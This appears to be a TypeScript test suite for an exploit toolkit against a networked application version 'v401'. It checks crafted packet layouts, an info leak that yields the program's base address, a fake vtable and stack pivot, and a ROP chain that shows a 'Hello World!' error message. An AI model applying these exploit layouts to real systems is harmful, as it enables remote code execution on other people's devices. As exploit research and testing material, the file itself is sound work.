import * as assert from "node:assert/strict";
import { test } from "node:test";
import { MAX_APPLICATION_ERROR_TEXT, TYPE2_MAGIC } from "../../../src/core/constants.ts";
import {
  buildApplicationErrorArg,
  requiredStoreCountForTextLength,
  validateAsciiText
} from "../../../src/core/error_arg.ts";
import { makeType2Packet, protoHeader, type WValues } from "../../../src/core/wire.ts";
import {
  buildChainACreationPayload,
  buildChainAMeshJoinPayload,
  buildChainAPrefill,
  buildChainAType7Payload,
  buildK1Payload,
  buildN1Packet,
  parseJoinResponseLeak
} from "../../../src/versions/v401/packets.ts";
import {
  V401_L3_BODY_LEN as L3_BODY_LEN,
  V401_MAIN_OFFSETS as MAIN_OFFSETS
} from "../../../src/versions/v401/profile.ts";
import { buildL3RopPayload, maxRopFrames, maxTextLengthForBothFields } from "../../../src/versions/v401/rop.ts";

const MAIN_BASE = 0x8504000n;
const W: WValues = {
  w20: 0xc0a8016c0000c000n,
  w28: 0x18083206,
  w2c: 0x016cc000
};

test("Chain A prefill and payload geometry matches the validated encrypted sequence", () => {
  const prefill = buildChainAPrefill("127.0.0.1", 45123);
  assert.equal(prefill.length, 0x5c0);
  assert.deepEqual(prefill.subarray(0, 4), TYPE2_MAGIC);
  assert.equal(prefill[4], 1);
  assert.equal(prefill[5], 0);
  assert.equal(prefill.readUInt32BE(0x5b8), 0x7f000001);
  assert.equal(prefill.readUInt16BE(0x5bc), 45123);

  const creation = buildChainACreationPayload(W, "127.0.0.1", 45123);
  assert.equal(creation.length, 0x590);
  assert.equal(creation.readUInt16BE(1), 0x530);
  assert.equal(creation.readUInt16BE(0x13), 0x1400);
  assert.equal(creation[0x18], 3);
  assert.equal(creation.readUInt16BE(0x548 + 1), 0x30);
  assert.equal(creation.readUInt16BE(0x548 + 0x13), 0x1400);
  const body = creation.subarray(0x560, 0x590);
  assert.deepEqual(body.subarray(0, 4), Buffer.from([1, 0, 8, 0]));
  assert.equal(body.readBigUInt64BE(4), W.w20);
  assert.equal(body.readUInt32BE(0x11), 0x7f000001);
  assert.equal(body.readUInt16BE(0x15), 45123);
  assert.equal(body.readBigUInt64BE(0x17), 0x1122334455667788n);
  assert.equal(body.readUInt32BE(0x1f), 0);
  assert.equal(body.readUInt32BE(0x23), 0x11223344);

  const type7 = buildChainAType7Payload(W);
  assert.equal(type7.length, 0x50);
  assert.equal(type7.readUInt16BE(1), 0x38);
  assert.equal(type7.readUInt16BE(0x13), 0x1400);
  const body7 = type7.subarray(0x18, 0x50);
  assert.equal(body7[0], 7);
  assert.equal(body7[1], 0);
  assert.equal(body7[4], 0);
  assert.equal(body7.readBigUInt64BE(5), W.w20);
  assert.equal(body7.readUInt32BE(0x0d), W.w28);
  assert.deepEqual(body7.subarray(0x11, 0x17), Buffer.from("0_0_0\0", "ascii"));
  assert.equal(body7[0x36], 0);
  assert.equal(body7[0x37], 0);

  const join = buildChainAMeshJoinPayload();
  assert.equal(join.length, 0x20);
  assert.equal(join.readUInt16BE(1), 8);
  assert.equal(join.readUInt16BE(0x13), 0x1800);
  assert.equal(join[0x18], 1);
  assert.equal(join[0x19], 0xfd);
});

test("SendJoinResponse leak parsing computes main_base from body[0x93:0x9b]", () => {
  const vptr = MAIN_BASE + BigInt(MAIN_OFFSETS.stationAddressVptr);
  assert.equal(vptr, 0x97dc620n);
  const body = Buffer.alloc(0xa4);
  body.writeBigUInt64LE(vptr, 0x93);
  const message = Buffer.concat([protoHeader(body.length, 0x1800), body]);
  const leak = parseJoinResponseLeak(message);
  assert.deepEqual(leak, { vptr });
  assert.equal(leak!.vptr - BigInt(MAIN_OFFSETS.stationAddressVptr), MAIN_BASE);

  const shortBody = Buffer.alloc(0x9f);
  const shortMessage = Buffer.concat([protoHeader(shortBody.length, 0x1800), shortBody]);
  assert.equal(parseJoinResponseLeak(shortMessage), null);
});

test("N-1 staging packet length and little-endian grid fields", () => {
  const packet = buildN1Packet(MAIN_BASE);
  assert.equal(packet.length, 0x517);
  assert.equal(packet[0], 1);
  assert.equal(packet.readUInt32BE(1), 0x512);
  const body = packet.subarray(5);
  assert.equal(body.length, 0x512);
  assert.equal(body.readBigUInt64LE(0x5e), MAIN_BASE + BigInt(MAIN_OFFSETS.fakeVptrV));
  assert.equal(body.readBigUInt64LE(0x8e), MAIN_BASE + BigInt(MAIN_OFFSETS.pivotMovSpX1));
  assert.equal(body.readBigUInt64LE(0x96), 0n);
  assert.equal(body[0xa6], 0);
  assert.equal(body.readBigUInt64LE(0x00), 0n);
});

test("K-1 payload body[3]=1, token fields, and valid embedded addresses", () => {
  const payload = buildK1Payload(W, "127.0.0.1");
  assert.equal(payload.length, 0x6f);
  assert.equal(payload.readUInt16BE(1), 0x57);
  assert.equal(payload.readUInt16BE(0x13), 0x1400);
  const body = payload.subarray(0x18, 0x18 + 0x57);
  assert.deepEqual(body.subarray(0, 4), Buffer.from([1, 0, 8, 1]));
  assert.equal(body.readBigUInt64BE(4), W.w20);
  assert.equal(body.readUInt32BE(0x0c), W.w28);
  assert.equal(body[0x10], 0);

  const record = body.subarray(0x11, 0x11 + 0x46);
  const checkSub = (base: number, port1: number, port2: number, key: bigint, fieldC: number): void => {
    assert.equal(record.readUInt32BE(base), 0x7f000001);
    assert.equal(record.readUInt16BE(base + 4), port1);
    assert.equal(record.readBigUInt64BE(base + 6), key);
    assert.equal(record.readUInt32BE(base + 0x0e), 0);
    assert.equal(record.readUInt32BE(base + 0x12), fieldC);
    assert.equal(record.readUInt32BE(base + 0x1d), 0x7f000001);
    assert.equal(record.readUInt16BE(base + 0x21), port2);
  };
  checkSub(0x00, 20000, 20001, 0x8877665544332211n, W.w2c);
  checkSub(0x23, 20002, 20003, 0x1111222233334444n, 0x22223344);

  const encrypted = makeType2Packet(payload, Buffer.alloc(16, 0x22), "127.0.0.1", 0x0102030405060301n);
  assert.equal(encrypted.plaintext.length, 0x70);
  assert.equal(encrypted.plaintext[0x6f], 0xff);
});

test("L-3 ROP payload matches ryu401_hello.py frame layout and park target", () => {
  const rop = buildL3RopPayload("Hello World!", MAIN_BASE);
  assert.equal(rop.storeCount, 6);
  assert.equal(rop.framesUsed, 7);
  assert.equal(rop.maxFrames, maxRopFrames());
  assert.equal(rop.maxFrames, Math.floor((L3_BODY_LEN - 0x7c) / 0x50));
  assert.equal(rop.body.length, L3_BODY_LEN);
  assert.equal(rop.payload.length, 0x30 + L3_BODY_LEN);

  const body = rop.body;
  assert.equal(body[0], 0x20);
  assert.equal(body[1], 0);
  assert.equal(body.readUInt32BE(4), 0x1000);
  assert.equal(body[8], 2);
  assert.equal(body[9], 0);
  assert.equal(body[10], 1);
  assert.equal(body[11], 249);

  const abs = (offset: number): bigint => MAIN_BASE + BigInt(offset);
  assert.equal(body.readBigUInt64LE(0x0c), 0n);
  assert.equal(body.readBigUInt64LE(0x1c), 0n);
  assert.equal(body.readBigUInt64LE(0x24), abs(MAIN_OFFSETS.popG1));
  assert.equal(body.readBigUInt64LE(0x2c), 0n);
  assert.equal(body.readBigUInt64LE(0x34), abs(MAIN_OFFSETS.popG2));

  const S0 = 0x3c;
  assert.equal(body.readBigUInt64LE(S0 + 0x10), abs(MAIN_OFFSETS.storeX1));
  assert.equal(body.readBigUInt64LE(S0 + 0x28), abs(MAIN_OFFSETS.scratch));
  assert.equal(body.readBigUInt64LE(S0 + 0x38), abs(MAIN_OFFSETS.callG3));

  const storeValues = [
    0x0000000000000102n,
    0x552d6e6500000001n,
    0x6c6c654800000053n,
    0x21646c726f57206fn,
    0x6c6c654800000000n,
    0x21646c726f57206fn
  ];
  const storeOffsets = [0x00, 0x08, 0x10, 0x18, 0x810, 0x818];
  for (let k = 0; k < 6; k += 1) {
    const base = 0x7c + k * 0x50;
    assert.equal(body.readBigUInt64LE(base + 0x18), storeValues[k]);
    assert.equal(
      body.readBigUInt64LE(base + 0x20),
      k === 5 ? abs(MAIN_OFFSETS.showApplicationError) : abs(MAIN_OFFSETS.storeX1)
    );
    assert.equal(
      body.readBigUInt64LE(base + 0x38),
      k === 5 ? abs(MAIN_OFFSETS.scratch) : abs(MAIN_OFFSETS.scratch) + BigInt(storeOffsets[k + 1])
    );
    assert.equal(body.readBigUInt64LE(base + 0x48), abs(MAIN_OFFSETS.callG3));
  }

  const finalBase = 0x7c + 6 * 0x50;
  assert.equal(finalBase, 0x25c);
  assert.equal(body.readBigUInt64LE(finalBase + 0x18), 0n);
  assert.equal(body.readBigUInt64LE(finalBase + 0x48), abs(MAIN_OFFSETS.parkLoop));
  assert.equal(finalBase + 0x50, 0x2ac);

  assert.equal(rop.payload.readUInt16BE(0x01), 0);
  assert.equal(rop.payload.readUInt16BE(0x13), 0x7777);
  assert.equal(rop.payload.readUInt16BE(0x19), L3_BODY_LEN);
  assert.equal(rop.payload.readUInt16BE(0x18 + 0x13), 0x1800);
  assert.deepEqual(rop.payload.subarray(0x30), body);
});

test("optional ASCII text is NUL-padded and bounded by the ROP frame budget", () => {
  const short = buildApplicationErrorArg("Hi");
  assert.equal(short.arg.subarray(0x14, 0x17).toString("ascii"), "Hi\0");
  assert.equal(short.arg.subarray(0x814, 0x817).toString("ascii"), "Hi\0");
  assert.equal(short.stores.length, 4);

  assert.equal(requiredStoreCountForTextLength(12), 6);
  assert.equal(requiredStoreCountForTextLength(28), 10);
  assert.equal(maxTextLengthForBothFields(), 28);

  const maxText = "A".repeat(maxTextLengthForBothFields());
  const maxRop = buildL3RopPayload(maxText, MAIN_BASE);
  assert.equal(maxRop.framesUsed, maxRop.maxFrames);
  assert.equal(maxRop.body.readBigUInt64LE(0x7c + 10 * 0x50 + 0x48), MAIN_BASE + BigInt(MAIN_OFFSETS.parkLoop));

  const tooLongForChain = "A".repeat(maxTextLengthForBothFields() + 1);
  assert.throws(() => buildL3RopPayload(tooLongForChain, MAIN_BASE), /fits at most|Maximum ASCII/);

  // Field-level maximum is still validated before the chain-fit check.
  assert.equal(MAX_APPLICATION_ERROR_TEXT, 0x7f0);
  assert.throws(() => validateAsciiText("A".repeat(MAX_APPLICATION_ERROR_TEXT + 1)), /0x7f0/);
  assert.throws(() => validateAsciiText("caf\u00e9"), /ASCII/);
  assert.throws(() => validateAsciiText("bad\0text"), /ASCII/);
  assert.doesNotThrow(() => validateAsciiText("line1\nline2\ttab"));
});
